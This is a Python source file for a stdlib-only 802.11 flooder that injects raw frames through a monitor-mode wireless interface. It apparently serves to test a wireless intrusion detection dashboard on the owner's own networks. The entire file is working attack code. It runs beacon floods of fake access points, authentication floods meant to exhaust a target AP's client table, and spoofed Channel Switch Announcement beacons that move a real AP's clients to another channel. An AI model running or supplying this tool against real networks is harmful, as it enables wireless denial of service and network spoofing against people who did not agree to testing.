#!/usr/bin/env python3
"""
flood_tool.py -- a tiny, dependency-free 802.11 flooder (stdlib only).

mdk4 isn't packaged for this OpenWrt target, so rather than cross-compile
it we craft the management frames ourselves and inject them through the
Alfa's monitor interface -- the same raw-802.11 approach wids_monitor.py
already uses to *parse* frames, just in the other direction.

Modes:
  beacon -- spew fake-AP beacons (random BSSID each frame; random SSID,
            or one fixed SSID with --ssid) so the air fills with bogus
            networks.
  auth   -- flood a target AP with authentication requests from random
            source MACs, to exhaust its client/association table.

Injection = a minimal radiotap header + the 802.11 frame, written to an
AF_PACKET raw socket bound to the monitor interface. Runs until killed
(the dashboard starts/stops it as the "kto" job).

Only for networks/devices you own or are authorized to test.
"""
import argparse
import os
import random
import socket
import string
import struct
import time

# Minimal radiotap header for TX: version 0, pad 0, length 8, and an
# empty present-flags bitmap (0). Drivers that support injection (the
# rtw88_8812au Alfa does -- aireplay works on it) accept this and fill
# in the rest themselves.
RADIOTAP = b"\x00\x00\x08\x00\x00\x00\x00\x00"

BROADCAST = b"\xff\xff\xff\xff\xff\xff"


def mac_bytes(mac_str):
    """'AA:BB:CC:DD:EE:FF' -> 6 raw bytes."""
    return bytes(int(b, 16) for b in mac_str.split(":"))


def random_mac():
    """
    A random locally-administered, unicast MAC: first octet has the
    'locally administered' bit (0x02) set and the 'multicast' bit (0x01)
    clear, so it's a valid-looking individual device address that won't
    collide with a real vendor OUI.
    """
    first = (random.randint(0, 255) & 0xFC) | 0x02
    return bytes([first] + [random.randint(0, 255) for _ in range(5)])


def random_ssid():
    n = random.randint(5, 12)
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(n))


def seq_control(n):
    """802.11 sequence-control field: sequence number in the top 12 bits."""
    return struct.pack("<H", (n & 0x0FFF) << 4)


def beacon_frame(bssid, ssid, channel, seq):
    """
    Build a complete beacon: 802.11 header + fixed params + IEs.
      FC 0x80,0x00 = management / subtype 8 (beacon)
      addr1 = broadcast, addr2 = addr3 = the (fake) BSSID
    """
    hdr = b"\x80\x00" + b"\x00\x00" + BROADCAST + bssid + bssid + seq_control(seq)
    # Fixed params: timestamp(8), beacon interval(2, 100 TU), caps(2, ESS).
    fixed = b"\x00" * 8 + struct.pack("<H", 100) + struct.pack("<H", 0x0001)
    ssid_b = ssid.encode("utf-8", "replace")[:32]
    ies = bytes([0, len(ssid_b)]) + ssid_b                       # SSID
    ies += bytes([1, 8]) + b"\x82\x84\x8b\x96\x0c\x12\x18\x24"   # supported rates
    ies += bytes([3, 1, channel & 0xFF])                         # DS param (channel)
    return RADIOTAP + hdr + fixed + ies


def csa_beacon_frame(bssid, ssid, cur_channel, new_channel, csa_count, seq):
    """
    A beacon that SPOOFS a real AP (uses its actual BSSID) and carries a
    Channel Switch Announcement element telling clients to move to
    `new_channel`. This is the CSA attack the CSA tab detects -- sending
    it lets you watch your own detector catch it live.
      CSA element (tag 37): mode(1=stop TX until switch), new channel, count
      `count` = beacons until the switch; a small number makes clients act
      sooner.
    IE order mirrors a normal beacon: SSID, rates, DS (current channel),
    then the CSA.
    """
    hdr = b"\x80\x00" + b"\x00\x00" + BROADCAST + bssid + bssid + seq_control(seq)
    fixed = b"\x00" * 8 + struct.pack("<H", 100) + struct.pack("<H", 0x0001)
    ssid_b = ssid.encode("utf-8", "replace")[:32]
    ies = bytes([0, len(ssid_b)]) + ssid_b                       # SSID
    ies += bytes([1, 8]) + b"\x82\x84\x8b\x96\x0c\x12\x18\x24"   # supported rates
    ies += bytes([3, 1, cur_channel & 0xFF])                     # DS param (current ch)
    ies += bytes([37, 3, 1, new_channel & 0xFF, csa_count & 0xFF])  # CSA element
    return RADIOTAP + hdr + fixed + ies


def auth_frame(target_bssid, src_mac, seq):
    """
    Build an open-system authentication request aimed at an AP.
      FC 0xB0,0x00 = management / subtype 11 (authentication)
      addr1 = AP, addr2 = random client, addr3 = AP
      body  = algorithm(0=open), auth-seq(1), status(0)
    """
    hdr = b"\xb0\x00" + b"\x00\x00" + target_bssid + src_mac + target_bssid + seq_control(seq)
    body = struct.pack("<HHH", 0, 1, 0)
    return RADIOTAP + hdr + body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True, help="monitor-mode interface to inject on")
    ap.add_argument("--mode", required=True, choices=["beacon", "auth", "csa"])
    ap.add_argument("--channel", type=int, default=0, help="channel (DS param / current channel)")
    ap.add_argument("--new-channel", type=int, default=0, help="csa mode: the channel to announce moving to")
    ap.add_argument("--csa-count", type=int, default=3, help="csa mode: beacons until the announced switch")
    ap.add_argument("--ssid", default="", help="beacon/csa SSID (beacon: blank = random each frame)")
    ap.add_argument("--bssid", default="", help="auth/csa mode: target AP BSSID")
    ap.add_argument("--pps", type=int, default=200, help="frames per second")
    ap.add_argument("--count", type=int, default=0, help="stop after N frames (0 = run until killed)")
    args = ap.parse_args()

    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    sock.bind((args.iface, 0))

    delay = 1.0 / max(1, args.pps)
    seq = 0
    channel = args.channel or 1

    def should_continue(sent):
        # --count 0 means run forever (until the job is killed); otherwise
        # stop after N frames -- used by the CSA tab's finite "send" burst.
        return args.count == 0 or sent < args.count

    if args.mode == "csa":
        if not args.bssid:
            raise SystemExit("csa mode needs --bssid (the AP to spoof)")
        if not args.new_channel:
            raise SystemExit("csa mode needs --new-channel")
        bssid = mac_bytes(args.bssid)
        ssid = args.ssid or "demo"
        print(f"[flood] CSA: spoofing {args.bssid} -> announce move to ch "
              f"{args.new_channel} (from ch {channel}), {args.count or 'inf'} frames", flush=True)
        sent = 0
        while should_continue(sent):
            try:
                sock.send(csa_beacon_frame(bssid, ssid, channel, args.new_channel,
                                           args.csa_count, seq))
            except OSError:
                pass
            seq = (seq + 1) & 0x0FFF
            sent += 1
            time.sleep(delay)
        print(f"[flood] CSA done ({sent} frames sent)", flush=True)
    elif args.mode == "auth":
        if not args.bssid:
            raise SystemExit("auth mode needs --bssid")
        target = mac_bytes(args.bssid)
        print(f"[flood] auth flood -> {args.bssid} on {args.iface} ({args.pps} pps)", flush=True)
        sent = 0
        while should_continue(sent):
            try:
                sock.send(auth_frame(target, random_mac(), seq))
            except OSError:
                pass  # transient TX error (channel busy, etc.) -- keep going
            seq = (seq + 1) & 0x0FFF
            sent += 1
            time.sleep(delay)
    else:  # beacon
        print(f"[flood] beacon flood on {args.iface} ch {channel} "
              f"(ssid={args.ssid or 'random'}, {args.pps} pps)", flush=True)
        sent = 0
        while should_continue(sent):
            ssid = args.ssid or random_ssid()
            try:
                sock.send(beacon_frame(random_mac(), ssid, channel, seq))
            except OSError:
                pass
            seq = (seq + 1) & 0x0FFF
            sent += 1
            time.sleep(delay)


if __name__ == "__main__":
    main()
